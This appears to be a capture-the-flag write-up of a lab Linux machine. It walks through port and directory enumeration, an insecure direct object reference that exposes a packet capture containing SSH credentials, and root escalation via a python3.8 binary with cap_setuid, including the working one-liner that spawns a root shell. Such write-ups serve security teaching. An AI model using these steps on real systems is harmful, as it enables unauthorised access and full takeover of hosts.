### 1. Reconnaissance

##### 1.1 Port enumeration

We start by scanning the target machine's ports looking for attack vectors and surface.

```bash
# rustscan to scan the target's ports
rustscan -a $target  --ulimit 5000 -g > scan.txt

# store the output in the ports variable
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

Once the open ports are identified, we run a more detailed scan to enumerate information about those ports:

```bash
nmap -p$ports -sSVC -oN scan2.txt $target -vvv --min-rate 5000

PORT   STATE SERVICE REASON         VERSION
21/tcp open  ftp     syn-ack ttl 63 vsftpd 3.0.3
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC2vrva1a+HtV5SnbxxtZSs+D8/EXPL2wiqOUG2ngq9zaPlF6cuLX3P2QYvGfh5bcAIVjIqNUmmc1eSHVxtbmNEQjyJdjZOP4i2IfX/RZUA18dWTfEWlNaoVDGBsc8zunvFk3nkyaynnXmlH7n3BLb1nRNyxtouW+q7VzhA6YK3ziOD6tXT7MMnDU7CfG1PfMqdU297OVP35BODg1gZawthjxMi5i5R1g3nyODudFoWaHu9GZ3D/dSQbMAxsly98L1Wr6YJ6M6xfqDurgOAl9i6TZ4zx93c/h1MO+mKH7EobPR/ZWrFGLeVFZbB6jYEflCty8W8Dwr7HOdF1gULr+Mj+BcykLlzPoEhD7YqjRBm8SHdicPP1huq+/3tN7Q/IOf68NNJDdeq6QuGKh1CKqloT/+QZzZcJRubxULUg8YLGsYUHd1umySv4cHHEXRl7vcZJst78eBqnYUtN3MweQr4ga1kQP4YZK5qUQCTPPmrKMa9NPh1sjHSdS8IwiH12V0=
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDqG/RCH23t5Pr9sw6dCqvySMHEjxwCfMzBDypoNIMIa8iKYAe84s/X7vDbA9T/vtGDYzS+fw8I5MAGpX8deeKI=
|   256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPbLTiQl+6W0EOi8vS+sByUiZdBsuz0v/7zITtSuaTFH
80/tcp open  http    syn-ack ttl 63 Gunicorn
| http-methods: 
|_  Supported Methods: HEAD GET OPTIONS
|_http-server-header: gunicorn
|_http-title: Security Dashboard
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

##### 1.2 FTP enumeration

We notice in the scan output that the FTP port is open. Let's check whether there are public exploits for the FTP version running on the target:

```
searchsploit vsftpd 3.0.3

vsftpd 3.0.3 - Remote Denial of Service    | multiple/remote/49719.py
```

The only exploit for that version is a remote DoS. Now let's try to log in with the anonymous user:

```
ftp $target                                                                                                                         
Connected to 10.129.113.104.
220 (vsFTPd 3.0.3)
Name (10.129.113.104:bda): anonymous
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed.
```

It did not let us in either, so there is no entry point through FTP.

##### 1.3 HTTP enumeration

The next service to assess is port **80/TCP**, running as the HTTP service. We try to look for public exploits:

```
searchsploit gunicorn  
          
Exploits: No Results
Shellcodes: No Results
```

No results. Let's enumerate the directories of the web application:

```
ffuf -ic -u http://$target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -mc 200,302

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.113.104/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,302
________________________________________________

                        [Status: 200, Size: 19386, Words: 8716, Lines: 389, Duration: 117ms]
data                    [Status: 302, Size: 208, Words: 21, Lines: 4, Duration: 126ms]
ip                      [Status: 200, Size: 17456, Words: 7275, Lines: 355, Duration: 124ms]
netstat                 [Status: 200, Size: 32613, Words: 15646, Lines: 488, Duration: 125ms]
capture                 [Status: 302, Size: 220, Words: 21, Lines: 4, Duration: 5171ms]
:: Progress: [87650/87650] :: Job [1/1] :: 355 req/sec :: Duration: [0:04:21] :: Errors: 0 ::
```

We see that we have 3 directories. When accessing the **capture** directory we notice a numeric value in the URL.

### 2. Exploitation

##### 2.1 IDOR

When changing the numeric value to 0 we see that the packet count is no longer 0, which tells us that this **.pcap** file contains traffic.

We have just exploited a vulnerability called IDOR (**Insecure Direct Object Reference**).

<img src="/budahacksecurity/uploads/md_images/cap/cap1.png" style="max-width:100%; border-radius:8px;">

When analyzing the **0.pcap** file we find the username and password. Now we can connect over SSH:

<img src="/budahacksecurity/uploads/md_images/cap/cap2.png" style="max-width:100%; border-radius:8px;">

### 3. Post-exploitation

##### 3.1 Privilege escalation

While enumerating the system I found a capability with excessive permissions, which we are going to abuse to jump from the user nathan to the user root:

```
getcap -r / 2>/dev/null

/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

We can see that the python3.8 binary has the following capabilities:

1. cap_setuid: this capability lets us change the ID of any user, including root's ID.

With this capability we are going to change our ID to root's ID:

```
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash -p")'
```

<img src="/budahacksecurity/uploads/md_images/cap/cap3.png" style="max-width:100%; border-radius:8px;">
